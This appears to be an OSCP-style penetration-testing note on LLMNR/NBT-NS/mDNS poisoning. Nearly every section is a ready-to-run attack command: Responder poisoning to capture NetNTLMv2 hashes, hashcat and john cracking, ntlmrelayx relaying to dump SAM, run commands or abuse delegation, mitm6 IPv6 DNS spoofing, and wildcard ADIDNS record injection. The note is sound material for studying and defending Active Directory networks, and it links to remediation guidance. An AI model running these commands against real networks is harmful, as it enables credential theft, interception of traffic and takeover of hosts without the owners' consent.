---
title: LLMNR / NBT-NS / mDNS poisoning
description: Poison name-resolution fallbacks with Responder to capture or relay NetNTLM
  hashes.
tags:
  - oscp
  - active-directory
  - poisoning
  - responder
  - relay
  - mitm
---

# LLMNR / NBT-NS / mDNS poisoning

> **Tool choice.** Use NetExec for scoped SMB inventory and signing posture checks. Keep passive analysis and event review as the fallback when active checks are unsuitable.

## Trigger / when to use

You have a foothold on the internal network (or a local segment) with **no credentials yet**, and Windows hosts are present. When DNS fails to resolve a name, Windows falls back to LLMNR (UDP 5355), NBT-NS (UDP 137), and mDNS (UDP 5353) — broadcast protocols with no authentication. Answer those requests and victims authenticate to **you**, handing over a NetNTLMv1/v2 hash you can crack or relay.

> Re-run this whenever you land on a new segment. A single mistyped share path from an admin can hand you Domain Admin.

> [!note] Why NetNTLMv2 keeps showing up
> Kerberos needs an SPN (a hostname). Accessing a resource by **IP address** (`\\192.168.10.10`) or via legacy/non-Windows software falls back to NTLM. Other NetNTLMv2 capture triggers beyond mistyped names: authenticated vulnerability scans, and embedded SMB image/icon links in Word docs, `.scf`/`.lnk` files, and web apps that fetch a UNC path.

## Step 1 — listen passively first (recon)

```bash
# NXC quick reference: nxc ldap --help
sudo responder -I <INTERFACE> -A            # Analyze mode: observe who's asking, poison nothing
```

Note which hosts emit LLMNR/NBT-NS and whether SMB signing is enforced (that decides capture vs. relay).

## Step 2 — poison and capture hashes

```bash
# NXC quick reference: nxc smb --help
sudo responder -I <INTERFACE>               # default: poison LLMNR/NBT-NS/mDNS, capture NetNTLM
sudo responder -I <INTERFACE> -wFv          # -w WPAD rogue proxy, -F force NTLM auth, -v verbose
```

Captured hashes print live and are logged under `/usr/share/responder/logs/` (and its SQLite DB). Save the hash for cracking:

```bash
# NXC quick reference: nxc smb --help
hashcat -m 5600 <HASH_FILE> /usr/share/wordlists/rockyou.txt   # crack NetNTLMv2
john --format=netntlmv2 --wordlist=rockyou.txt <HASH_FILE>     # alternative cracker
```

> [!note] NetNTLMv2 hashes are **not** usable for pass-the-hash — you must crack them, or relay them (Step 3).

## Step 3 — relay instead of crack (SMB signing OFF)

If the captured hash won't crack, relay the live authentication to another host where that account is local admin. **Turn off Responder's own SMB/HTTP servers first** so they don't steal the connection:

![[OSCP/_images/smb-relaying-flow.png|SMB relaying: the attacker forwards the victim's NTLMv2 challenge/response to a target server to gain access]]
*Relay flow: victim authenticates to the attacker (1,4,5,8), who forwards each step to the real target (2,3,6,7) until the target grants access.*

```bash
# NXC quick reference: nxc smb --help
# /etc/responder/Responder.conf  ->  SMB = Off   and   HTTP = Off
sudo responder -I <INTERFACE>               # poisoning only, servers disabled

# find hosts with SMB signing NOT required (relay targets)
nxc smb <SUBNET>/24 --gen-relay-list relay-targets.txt

# relay to those targets
impacket-ntlmrelayx -tf relay-targets.txt -smb2support                 # dump SAM on relay success
impacket-ntlmrelayx -t smb://<TARGET_IP> -smb2support -c '<COMMAND>'   # execute a command
impacket-ntlmrelayx -t ldap://<DC_IP> --delegate-access                # LDAP relay for delegation abuse
```

## IPv6 variant — mitm6 + relay to LDAP(s)

Windows prefers IPv6 DNS. Spoof it and most networks hand you machine/user auth with no interaction:

```bash
# NXC quick reference: nxc ldap --help
sudo mitm6 -d <DOMAIN>                                                 # rogue DHCPv6 + DNS
impacket-ntlmrelayx -6 -t ldaps://<DC_IP> -wh fakewpad.<DOMAIN> --delegate-access
```

## Beyond the broadcast domain (ADIDNS)

Responder only reaches one broadcast domain. Any authenticated AD user can create a **wildcard (`*`) DNS record** via LDAP so unresolved queries across the whole enterprise point at you:

```bash
# NXC quick reference: nxc smb --help
# Powermad (PowerShell)
Enable-ADIDNSNode -Node * -Data <RESPONDER_IP>        # add wildcard record
Disable-ADIDNSNode -Node *                            # remove it when done

# DNSUpdate.py (Linux)
python3 dnstool.py -u '<DOMAIN>\<USER>' -p '<PASS>' --action add --record '*' --data <RESPONDER_IP> <DC_IP>
python3 dnstool.py -u '<DOMAIN>\<USER>' -p '<PASS>' --action remove --record '*' <DC_IP>
```

> [!warning] Always remove the wildcard record afterward — it redirects legitimate enterprise-wide name resolution while it exists.

## Extract hashes from a packet capture (Pcredz)

If you have a PCAP instead of live Responder output:

```bash
# NXC quick reference: nxc smb --help
python3 ./Pcredz -f <capture.pcap>                   # extracts NetNTLMv2 into logs/NTLMv2.txt
hashcat -m 5600 logs/NTLMv2.txt /usr/share/wordlists/rockyou.txt
```

## Common pitfalls / quick alternatives

- **No hashes coming in** — DNS is resolving everything, or no Windows clients are active. Combine with `mitm6`, or wait for user activity / a login window.
- **Relay fails** — the target enforces SMB signing (DCs do by default). Use `--gen-relay-list` to pick only signing-off hosts.
- **Responder caught nothing but you still need creds** — fall back to [[OSCP/Reference/Active-Directory#AS-REP Roasting|AS-REP roasting]] and null-session enumeration.
- **Exam note:** Responder/relay are allowed, but don't leave broad poisoning running unattended against the whole subnet longer than needed.

## See also

- [[OSCP/Reference/Active-Directory#Impacket Reference|AD command bible — coercion & NTLM relay]]
- [[OSCP/06-Active-Directory/01-AD-Enumeration|AD enumeration technique]]
- [[OSCP/Reference/Credentials|Credentials reference (hashcat/John modes)]]
- Defenses: [[LLMNR NBT-NS Remediation]] (disable NBT-NS/LLMNR/mDNS via GPO, enforce SMB signing, create a legitimate WPAD record, private VLANs)
- Worked example: [[NanoCorp-Writeup]] (Responder capture → crack)
